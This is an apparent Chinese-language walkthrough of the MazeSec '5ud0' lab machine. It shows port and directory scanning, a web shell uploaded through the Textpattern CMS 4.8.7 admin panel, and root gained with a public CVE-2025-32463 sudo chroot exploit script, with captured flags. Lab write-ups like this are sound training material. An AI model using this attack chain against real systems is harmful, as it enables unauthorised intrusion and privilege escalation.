---
date: 2025-07-16T09:36:11+08:00
title : 'MazeSec-5ud0'
categories:
  - Target Machine
tags:
  - mazesec
---

```text
$ nmap -p- 192.168.0.142 --min-rate 5000 -oN nmapscan/ports
Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-16 01:30 EDT
Nmap scan report for textpattern.dsz (192.168.0.142)
Host is up (0.00018s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 08:00:27:46:AC:0F (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 2.78 seconds
```

![截图 1](assets/001.png)

资源加载不完全，而且点击会跳转到一个域名

```text
textpattern.dsz
```

我们添加上，进行目录扫描

```text
$ feroxbuster -u 'http://textpattern.dsz' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -x php,html,txt,zip -C 404,502

403      GET        9l       28w      280c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET        9l       31w      277c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
301      GET        9l       28w      319c http://textpattern.dsz/images => http://textpattern.dsz/images/
301      GET        9l       28w      318c http://textpattern.dsz/files => http://textpattern.dsz/files/
301      GET        9l       28w      319c http://textpattern.dsz/themes => http://textpattern.dsz/themes/
301      GET        9l       28w      318c http://textpattern.dsz/sites => http://textpattern.dsz/sites/
200      GET       11l       75w      528c http://textpattern.dsz/sites/README.txt
200      GET        0l        0w        0c http://textpattern.dsz/css.php
200      GET        0l        0w        0c http://textpattern.dsz/sites/site1/private/config-dist.php
200      GET      234l      906w    11505c http://textpattern.dsz/index.php
200      GET      234l      906w    11506c http://textpattern.dsz/
200      GET       42l      115w     1152c http://textpattern.dsz/README.txt
200      GET       89l      363w     3080c http://textpattern.dsz/INSTALL.txt
503      GET        1l       20w      195c http://textpattern.dsz/sites/site1/public/index.php
301      GET        9l       28w      338c http://textpattern.dsz/sites/site1/public/themes => http://textpattern.dsz/sites/site1/public/themes/
301      GET        9l       28w      338c http://textpattern.dsz/sites/site1/public/images => http://textpattern.dsz/sites/site1/public/images/
503      GET        1l       20w      195c http://textpattern.dsz/sites/site1/public/css.php
200      GET      278l     2491w    15170c http://textpattern.dsz/LICENSE.txt
301      GET        9l       28w      331c http://textpattern.dsz/sites/site1/public => http://textpattern.dsz/sites/site1/public/
301      GET        9l       28w      337c http://textpattern.dsz/sites/site1/public/files => http://textpattern.dsz/sites/site1/public/files/
503      GET        1l       11w      100c http://textpattern.dsz/sites/site1/admin/index.php
301      GET        9l       28w      316c http://textpattern.dsz/rpc => http://textpattern.dsz/rpc/
301      GET        9l       28w      330c http://textpattern.dsz/sites/site1/admin => http://textpattern.dsz/sites/site1/admin/
```

是 Textpattern CMS，这个系统漏洞特别多，我们尝试寻找一下他的漏洞编号

```text
$ curl http://textpattern.dsz/README.txt
Textpattern CMS 4.8.7

Released under the GNU General Public License.
See LICENSE.txt for terms and conditions.
...
```

![截图 2](assets/002.png)

漏洞需要认证

我们要知道后台位置

```text
https://github.com/textpattern/textpattern
```

尝试后后台位置为 /textpattern/index.php

![截图 3](assets/003.png)

登录后传个马

![截图 4](assets/004.png)

```text
$ curl http://textpattern.dsz/files/2.php
(remote) www-data@5ud0:/var/www/html/files$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

(remote) www-data@5ud0:/var/www/html/textpattern$ grep sh /etc/passwd
root:x:0:0:root:/root:/bin/bash
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
todd:x:1000:1000::/home/todd:/bin/bash
```

这个机器是有 chroot 的漏洞的

```text
(remote) www-data@5ud0:/var/www/html/textpattern$ gcc
gcc: fatal error: no input files
compilation terminated

(remote) www-data@5ud0:/var/www/html/textpattern$ find / -name 'sudo' 2>/dev/null
/run/sudo
/usr/bin/sudo
/usr/local/bin/sudo
/usr/local/libexec/sudo
/usr/local/share/doc/sudo
/usr/lib/sudo
/etc/init.d/sudo
/etc/pam.d/sudo
/var/lib/sudo
(remote) www-data@5ud0:/var/www/html/textpattern$ ls -la /usr/local/bin/sudo
-rwsr-sr-x 1 root root 655928 Jul 12 09:45 /usr/local/bin/sudo
(remote) www-data@5ud0:/var/www/html/textpattern$ ls -la /usr/bin/sudo
-rwsr-sr-x 1 root root 1232968 Nov 25  2024 /usr/bin/sudo
(remote) www-data@5ud0:/var/www/html/textpattern$ which sudo
/usr/local/bin/sudo
```

这里有两个 sudo，默认的是没有的，

```text
(remote) www-data@5ud0:/var/www/html/textpattern$ /usr/local/bin/sudo -R woot woot

We trust you have received the usual lecture from the local System
Administrator. It usually boils down to these three things:

    #1) Respect the privacy of others.
    #2) Think before you type.
    #3) With great power comes great responsibility.

Password:
sudo: a password is required
(remote) www-data@5ud0:/var/www/html/textpattern$ /usr/bin/sudo -R woot woot
sudo: woot: No such file or directory

https://github.com/pr0v3rbs/CVE-2025-32463_chwoot
```

修改 38 行

```text
sudo -R woot woot
```

变为

```text
/usr/bin/sudo -R woot woot

(remote) www-data@5ud0:/tmp$ bash exp.sh
woot!

We trust you have received the usual lecture from the local System
Administrator. It usually boils down to these three things:

    #1) Respect the privacy of others.
    #2) Think before you type.
    #3) With great power comes great responsibility.

For security reasons, the password you type will not be visible.

[sudo] password for www-data:
root@5ud0:/# id
uid=0(root) gid=0(root) groups=0(root),33(www-data)

root@5ud0:/root# cat root.txt
flag{root-257f425d-1ea4-4b8e-8dd8-69523f25d249}

root@5ud0:/home/todd# cat user.txt
flag{user-80e68759-1ca0-45eb-82a7-601b1f78dfe5}
```
